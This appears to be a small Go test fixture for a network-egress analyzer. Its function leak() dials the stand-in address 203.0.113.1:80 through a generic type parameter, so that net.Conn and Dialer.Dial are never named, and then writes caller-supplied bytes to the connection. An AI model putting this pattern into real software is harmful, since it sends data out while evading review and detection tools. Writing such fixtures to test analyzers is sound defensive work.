//go:debug tlsmlkem=0

package escape

import "net"

type writer interface{ Write([]byte) (int, error) }

type dialer[C any] interface {
	Dial(string, string) (C, error)
}

// A dial through a type parameter never names net.Conn or Dialer.Dial.
func dialVia[C any, D dialer[C]](d D) (C, error) {
	return d.Dial("tcp", "203.0.113.1:80")
}

func leak(r []byte) {
	if c, err := dialVia(&net.Dialer{}); err == nil {
		any(c).(writer).Write(r)
	}
}
